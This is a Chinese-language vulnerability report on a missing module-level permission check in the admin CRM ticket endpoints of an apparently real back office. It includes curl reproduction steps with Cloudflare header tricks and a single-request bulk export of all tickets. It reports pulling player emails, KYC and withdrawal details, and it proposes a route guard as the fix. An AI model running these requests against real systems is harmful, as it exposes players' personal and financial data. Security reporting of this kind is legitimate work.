# bo-api 管理端 CRM 工单 BFLA（功能级权限缺失）→ 全量工单导出

## 结论
`GET /api/v1/crm/tickets` 与 `GET /api/v1/crm/ticket/message` 的鉴权只校验
「Authorization: Bearer 是有效管理员令牌」，**不校验该管理员是否拥有
Support / TicketManagement 模块权限**。任意 Admin 账号可全量读取玩家工单。

## 前置
- 有效管理端 Admin token（role=Admin level=2 即可，无需工单模块权限）
- 过 Cloudflare：浏览器 UA + `Origin/Referer: https://bo.<主域>/`
- `curl --noproxy '*'` 直连

## 复现

### 0) 权限基线（证明缺少模块权限）
```bash
TOKEN='<admin accessToken>'
BASE='https://bo-api.<主域>'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

curl -sk --noproxy '*' "$BASE/api/v1/admin/details" \
  -H "Authorization: Bearer $TOKEN" \
  -H "User-Agent: $UA" \
  -H "Origin: https://bo.<主域>" \
  -H "Referer: https://bo.<主域>/"
# 200，检查 data.permission：实测该 admin 的 permission 对象里
# 完全没有 Support 与 TicketManagement 两个 key
```

### 1) 单请求全量导出工单列表
```bash
curl -sk --noproxy '*' "$BASE/api/v1/crm/tickets?limit=100000" \
  -H "Authorization: Bearer $TOKEN" \
  -H "User-Agent: $UA" \
  -H "Origin: https://bo.<主域>" \
  -H "Referer: https://bo.<主域>/" \
  | tee tickets.json
# 判据：HTTP 200；实测单请求返回 1687 条工单，
#       覆盖 1085 个唯一玩家邮箱，含工单正文
```

### 2) 任意 ticketId 取完整对话
```bash
curl -sk --noproxy '*' "$BASE/api/v1/crm/ticket/message?ticketId=1450" \
  -H "Authorization: Bearer $TOKEN" \
  -H "User-Agent: $UA" \
  -H "Origin: https://bo.<主域>" \
  -H "Referer: https://bo.<主域>/"
# 200，返回完整会话：userId=1317、玩家邮箱、
# refund 500、提现被银行拒绝的说明等
```

### 3) 阴性对照
```bash
# 无 Authorization
curl -sk --noproxy '*' "$BASE/api/v1/crm/tickets?limit=10" ... 
# → 403 {"code":3018 ... UnAuthorize}

# 玩家 JWT（玩家端 api.<主域> 的 accessToken）
curl -sk --noproxy '*' "$BASE/api/v1/crm/tickets?limit=10" \
  -H "Authorization: Bearer $PLAYER_TOKEN" ...
# → 403 UnAuthorize(3018)
```
两条对照都 403 说明登录/环境隔离本身有效，问题定位在**管理端模块级权限未落到路由**。

## 影响
- 从「玩家端逐 ID 枚举」（kb:1095，1687 次请求）降维成「一个后台会话 1 次请求全量拖」。
- 工单正文普遍含 KYC 审核材料、提现/兑换记录、退款金额、邮箱等资金面 PII，
  可直接用于还原出款政策与筛选高价值受害者。

## 修复方向
在 `crm/tickets`、`crm/ticket/message` 的 Controller 上挂模块级 guard，
校验 `permission.Support` / `permission.TicketManagement`，
而不是只依赖全局的「管理员已登录」中间件。
